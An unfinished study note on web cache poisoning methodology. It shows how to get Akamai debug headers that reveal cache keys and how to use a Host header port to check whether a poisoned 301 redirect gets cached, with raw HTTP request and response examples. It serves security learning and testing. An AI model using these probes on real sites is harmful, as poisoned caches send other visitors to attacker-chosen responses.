# Web Cache Poisoning

### Methodology

![image.png](Web%20Cache%20Poisoning/image.png)

#### Select a Cache Oracle

the cache oracle should also reflect the entire URL and at least one query parameter. This will help us find discrepancies between the cache's parameter parsing and the application's - more on that later.

If you're really lucky, and you ask the oracle nicely, it will tell you the cache key. Or at least give you three conflicting cache keys, each with an element of truth:

```jsx
GET /?param=1 HTTP/1.1
Host: example.com
Origin: zxcv
Pragma: akamai-x-get-cache-key, akamai-x-get-true-cache-key

HTTP/1.1 200 OK
X-Cache-Key: /example.com/index.loggedout.html?akamai-transform=9 cid=__Origin=zxcv
X-Cache-Key-Extended-Internal-Use-Only: /example.com/index.loggedout.html?akamai-transform=9 vcd=1234 cid=__Origin=zxcv
X-True-Cache-Key: /example.com/index.loggedout.html vcd=1234 cid=__Origin=zxcv
```

> `Pragma` is an old-school HTTP header used for cache-related instructions (it predates the more modern `Cache-Control` header). Akamai repurposed it as a secret handshake: if you send `Pragma` with the magic values `akamai-x-get-cache-key` or `akamai-x-get-true-cache-key`, Akamai's edge servers recognize that as a debug command. Instead of just serving you the page, the response includes extra debug headers (`X-Cache-Key`, `X-True-Cache-Key`, etc.) that tell you exactly how Akamai filed this request away in its cache.
> 

#### **Probe Key Handling**

the next step is to ask it a series of questions to identify whether our request is transformed in any way when it's saved in the cache key.

For our cache oracle, we'll use the target's homepage because it's reflecting the Host header and has a response header that tells us whether we got a cache hit or not:

```jsx
GET / HTTP/1.1
Host: redacted.com

HTTP/1.1 301 Moved Permanently
Location: https://redacted.com/en
CF-Cache-Status: MISS
```

First, we add our value:

```jsx
GET / HTTP/1.1
Host: redacted.com:1337

HTTP/1.1 301 Moved Permanently
Location: https://redacted.com:1337/en
CF-Cache-Status: MISS
```

Then we remove the port, replay the request, and see if we get a cache hit:

```jsx
GET / HTTP/1.1
Host: redacted.com

HTTP/1.1 301 Moved Permanently
Location: https://redacted.com:1337/en
CF-Cache-Status: HIT
```

### **Constructing a web cache poisoning attack**

#### <u>**Identify and evaluate unkeyed inputs**</u>

: Any web cache poisoning attack relies on manipulation of unkeyed inputs, such as headers.

You can identify unkeyed inputs manually by adding random inputs to requests and observing whether or not they affect the response. This can be obvious, such as reflecting the input in the response directly, or triggering an entirely different response. 

### **Exploiting cache design flaws**

Step 1 - identify Cache Oracle [ endpoint to test ]

Step 2 - add cache buster

Step 3 -
